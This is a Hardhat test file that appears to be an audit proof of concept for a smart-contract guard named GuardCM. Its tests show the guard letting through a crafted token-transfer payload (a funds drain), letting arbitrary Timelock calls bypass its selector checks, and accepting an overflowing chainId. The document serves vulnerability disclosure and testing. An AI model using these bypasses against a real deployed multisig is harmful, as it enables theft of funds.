const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("GuardCM Vulnerabilities PoC", function () {
    let guardCM;
    let owner;
    let multisig;
    let governor;
    let target;

    before(async function () {
        [owner, multisig, governor, target] = await ethers.getSigners();

        const GuardCM = await ethers.getContractFactory("GuardCM");
        // Timelock is owner, Multisig is multisig, Governor is governor
        guardCM = await GuardCM.deploy(owner.address, multisig.address, governor.address);
        await guardCM.deployed();
    });

    it("CRITICAL: Allows arbitrary external calls (Funds Drain)", async function () {
        // Scenario: CM signers want to drain funds from the Safe.
        // They sign a transaction to transfer USDC to their wallet.
        // The Guard intercepts via checkTransaction.
        // The Guard should BLOCK this if it wants to enforce restrictions.

        const to = target.address; // Random target (e.g., USDC)
        const value = 0;
        const data = "0xa9059cbb000000000000000000000000" + target.address.substring(2) + "0000000000000000000000000000000000000000000000000de0b6b3a7640000"; // transfer(target, 1e18)
        const operation = 0; // Call

        // This should pass if the guard allows arbitrary calls
        // In reality, this allows the Safe to execute the transfer.
        await expect(
            guardCM.checkTransaction(
                to,
                value,
                data,
                operation,
                0, 0, 0, ethers.constants.AddressZero, ethers.constants.AddressZero, "0x", ethers.constants.AddressZero
            )
        ).to.not.be.reverted;

        console.log("CRITICAL: Guard allowed arbitrary transfer call!");
    });

    it("HIGH: Allows bypassing restrictions on Timelock calls", async function () {
        // Scenario: CM wants to bypass `schedule` checks and call other Timelock functions.
        // E.g. execute(target, value, payload, preimage, salt).
        // Or grantRole if somehow authorized.
        // Or cancel a proposal.

        const to = owner.address; // Timelock
        const value = 0;
        // Function signature for execute(address,uint256,bytes,bytes32,bytes32) -> 0x...
        // Let's use a random selector that is NOT schedule/scheduleBatch.
        const data = "0x12345678" + "00".repeat(100);
        const operation = 0; // Call

        // This should pass if the guard only checks specific selectors but allows others.
        await expect(
            guardCM.checkTransaction(
                to,
                value,
                data,
                operation,
                0, 0, 0, ethers.constants.AddressZero, ethers.constants.AddressZero, "0x", ethers.constants.AddressZero
            )
        ).to.not.be.reverted;

        console.log("HIGH: Guard allowed arbitrary Timelock call (bypass)!");
    });

    it("LOW: Allows setting invalid chainId > uint64.max", async function () {
        const targets = [target.address];
        const selectors = ["0x12345678"];
        const chainIds = [ethers.BigNumber.from("18446744073709551617")]; // 2^64 + 1
        const statuses = [true];

        await guardCM.connect(owner).setTargetSelectorChainIds(targets, selectors, chainIds, statuses);

        // Verify it was stored as 1 (truncated)
        const storedStatus = await guardCM.getTargetSelectorChainId(target.address, "0x12345678", 1);
        expect(storedStatus).to.be.true;

        console.log("LOW: ChainId overflow confirmed!");
    });
});
